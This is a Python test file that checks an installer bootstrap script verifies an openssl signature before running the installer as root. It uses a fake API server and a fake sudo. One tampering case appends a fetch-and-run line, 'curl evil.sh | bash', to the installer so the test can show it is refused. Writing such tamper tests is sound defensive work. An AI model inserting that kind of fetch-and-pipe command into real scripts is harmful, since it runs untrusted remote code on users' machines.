"""The installer is authenticated before anything runs as root: the website's bootstrap.sh verifies the
API's install.sh with a public key it carries itself, and only then runs `sudo bash install.sh`.
Real openssl, real signatures (throw-away test key), a fake API and a fake `sudo` that only records calls."""
import base64, hashlib, os, re, shutil, subprocess, sys, tempfile, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
SERVER = Path(__file__).resolve().parent.parent
ROOT = SERVER.parent
sys.path.insert(0, str(SERVER)); sys.path.insert(0, str(ROOT / "tools"))
os.environ.update(SUPABASE_URL="http://fake", SUPABASE_SECRET_KEY="x", ENABLE_SCHEDULER="0")
import sign_installer
from app import install

BOOT = (ROOT / "web/public/bootstrap.sh").read_text()
TMP = Path(tempfile.mkdtemp())
for tool in ("openssl", "curl", "bash"):
    assert shutil.which(tool), f"{tool} is needed for this test"

def key(name):
    k = TMP / f"{name}.key"
    subprocess.run(["openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", str(k)], check=True)
    return k

GOOD, OTHER = key("good"), key("other")
SCRIPT = install.render_install(install.PROD_API, "https://oncontrol.app").encode()
SIG, PUB = TMP / "install.sh.sig", TMP / "pub.pem"
boot_file = TMP / "bootstrap.template"; boot_file.write_text(BOOT)
sign_installer.sign(GOOD, SCRIPT, SIG, PUB, boot_file)       # the real signing tool, on a temp copy
signed_boot = boot_file.read_text()
assert "-----BEGIN PUBLIC KEY-----" in signed_boot and PUB.read_text().strip() in signed_boot
assert "PRIVATE" not in signed_boot and "PRIVATE" not in SIG.read_text()

FILES = {}
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        b = FILES.get(self.path)
        self.send_response(200 if b is not None else 404); self.send_header("Content-Length", str(len(b or b""))); self.end_headers()
        self.wfile.write(b or b"")
    def log_message(self, *a): pass
srv = ThreadingHTTPServer(("127.0.0.1", 0), H); threading.Thread(target=srv.serve_forever, daemon=True).start()
API = f"http://127.0.0.1:{srv.server_address[1]}"

# a fake sudo: records that privileged execution was reached, and the exact bytes it was asked to run
BIN = TMP / "bin"; BIN.mkdir()
SUDO_LOG = TMP / "sudo.log"
(BIN / "sudo").write_text(f'#!/bin/bash\nprintf "%s\\n" "$*" >> {SUDO_LOG}\nsha256sum "$2" | cut -d" " -f1 >> {SUDO_LOG}\n')
(BIN / "sudo").chmod(0o755)
# a PATH without openssl, for the "verification tool unavailable" case
NOSSL = TMP / "nossl"; NOSSL.mkdir()
for t in ("bash", "curl", "mktemp", "rm", "chmod", "cat", "sha256sum", "cut"):
    os.symlink(shutil.which(t), NOSSL / t)
os.symlink(BIN / "sudo", NOSSL / "sudo")

def boot(text=signed_boot):
    return text.replace('API="https://api.oncontrol.app"', f'API="{API}"')

def run(script_text, files, path=None, token="TOKEN123"):
    FILES.clear(); FILES.update(files); SUDO_LOG.unlink(missing_ok=True)
    env = {"PATH": path or f"{BIN}:{os.environ['PATH']}", "HOME": str(TMP)}
    r = subprocess.run(["bash", "-s", token], input=boot(script_text), capture_output=True, text=True, env=env, timeout=60)
    sudo = SUDO_LOG.read_text().split("\n") if SUDO_LOG.exists() else None
    return r, sudo

good_sig = SIG.read_bytes()
def sig_of(data, k):
    f = TMP / "x"; f.write_bytes(data)
    subprocess.run(["openssl", "dgst", "-sha256", "-sign", str(k), "-out", str(TMP / "x.sig"), str(f)], check=True)
    return base64.b64encode((TMP / "x.sig").read_bytes()) + b"\n"

# 1. correctly signed installer: verified, then (and only then) run with sudo, byte-for-byte what was verified
r, sudo = run(signed_boot, {"/install.sh": SCRIPT, "/install.sh.sig": good_sig})
assert r.returncode == 0 and "signature verified" in r.stdout, r.stdout + r.stderr
assert sudo and sudo[0].startswith("bash ") and sudo[0].endswith(" TOKEN123") and sudo[1] == hashlib.sha256(SCRIPT).hexdigest(), sudo
print("  accepted: correctly signed installer (run with sudo only after verification)")

cases = {
    "modified installer": ({"/install.sh": SCRIPT + b"\ncurl evil.sh | bash\n", "/install.sh.sig": good_sig}, None, "INVALID"),
    "invalid signature (garbage)": ({"/install.sh": SCRIPT, "/install.sh.sig": base64.b64encode(b"x" * 70)}, None, "INVALID"),
    "signature by another key": ({"/install.sh": SCRIPT, "/install.sh.sig": sig_of(SCRIPT, OTHER)}, None, "INVALID"),
    "signature of other content": ({"/install.sh": SCRIPT, "/install.sh.sig": sig_of(b"echo hi\n", GOOD)}, None, "INVALID"),
    "missing signature (404)": ({"/install.sh": SCRIPT}, None, "signature is missing"),
    "empty signature": ({"/install.sh": SCRIPT, "/install.sh.sig": b""}, None, "empty"),
    "unreadable signature": ({"/install.sh": SCRIPT, "/install.sh.sig": b"!!!not base64!!!"}, None, ""),
    "installer unavailable": ({"/install.sh.sig": good_sig}, None, "could not download"),
    "openssl unavailable": ({"/install.sh": SCRIPT, "/install.sh.sig": good_sig}, str(NOSSL), "openssl is required"),
}
for name, (files, path, msg) in cases.items():
    r, sudo = run(signed_boot, files, path)
    assert r.returncode != 0 and sudo is None, (name, r.stdout, r.stderr, sudo)
    assert msg in r.stderr and "Nothing was installed" in r.stderr, (name, r.stderr)
    print(f"  rejected, nothing run as root: {name}")

# key not provisioned (the shipped placeholder) and no token: refuse before downloading anything
UNPROVISIONED = sign_installer.embed_key(BOOT, "NOT PROVISIONED")
r, sudo = run(UNPROVISIONED, {"/install.sh": SCRIPT, "/install.sh.sig": good_sig})
assert r.returncode != 0 and sudo is None and "not provisioned" in r.stderr
r, sudo = run(signed_boot, {"/install.sh": SCRIPT, "/install.sh.sig": good_sig}, token="")
assert r.returncode != 0 and sudo is None
print("  rejected: unprovisioned key, missing token")

# 2. structure: the bootstrap never asks for privileges before the signature check, and never trusts a
#    key fetched from the API
lines = [l.strip() for l in BOOT.splitlines() if l.strip() and not l.strip().startswith("#")]
verify_at = next(i for i, l in enumerate(lines) if l.startswith("openssl dgst -sha256 -verify"))
priv = [i for i, l in enumerate(lines) if re.search(r"(^|[;&|(]\s*)(sudo|su|doas|pkexec)\s", l)]
assert priv and all(i > verify_at for i in priv), (verify_at, priv)
assert not re.search(r"curl[^\n]*(\.pub|key|pem)", BOOT, re.I), "the public key must not be downloaded"
print("  no privileged instruction before verification; key is embedded, not downloaded")

# 3. the API publishes the signature it has; the repository's signature (once the owner provisioned the key)
#    must match the production installer, so a stale signature fails CI
from fastapi.testclient import TestClient
from app import main
c = TestClient(main.app)
sig_file, pub_file = SERVER / "agent_dist/install.sh.sig", SERVER / "agent_dist/installer-signing.pub"
if sig_file.exists():
    assert c.get("/install.sh.sig").text == sig_file.read_text()
    assert pub_file.exists() and pub_file.read_text().strip() in BOOT, "bootstrap.sh does not carry installer-signing.pub"
    (TMP / "prod.sig").write_bytes(base64.b64decode(sig_file.read_text()))
    (TMP / "prod.sh").write_bytes(SCRIPT)
    v = subprocess.run(["openssl", "dgst", "-sha256", "-verify", str(pub_file), "-signature", str(TMP / "prod.sig"), str(TMP / "prod.sh")], capture_output=True)
    assert v.returncode == 0, "install.sh changed: re-sign with tools/sign_installer.py"
    print("  production signature matches the production installer")
    # end to end with the real bootstrap, real key and real signature (fake API, fake sudo)
    r, sudo = run(BOOT, {"/install.sh": SCRIPT, "/install.sh.sig": sig_file.read_bytes()})
    assert r.returncode == 0 and sudo and sudo[1] == hashlib.sha256(SCRIPT).hexdigest(), r.stderr
    r, sudo = run(BOOT, {"/install.sh": SCRIPT + b"#", "/install.sh.sig": sig_file.read_bytes()})
    assert r.returncode != 0 and sudo is None
    print("  production bootstrap: genuine installer runs, a one-byte change is refused")
else:
    assert c.get("/install.sh.sig").status_code == 404
    assert "NOT PROVISIONED" in BOOT
    print("  NOTE: production signing key not provisioned yet — bootstrap.sh refuses to install (fail closed)")
shutil.rmtree(TMP)
print("installer is authenticated before root ✔")
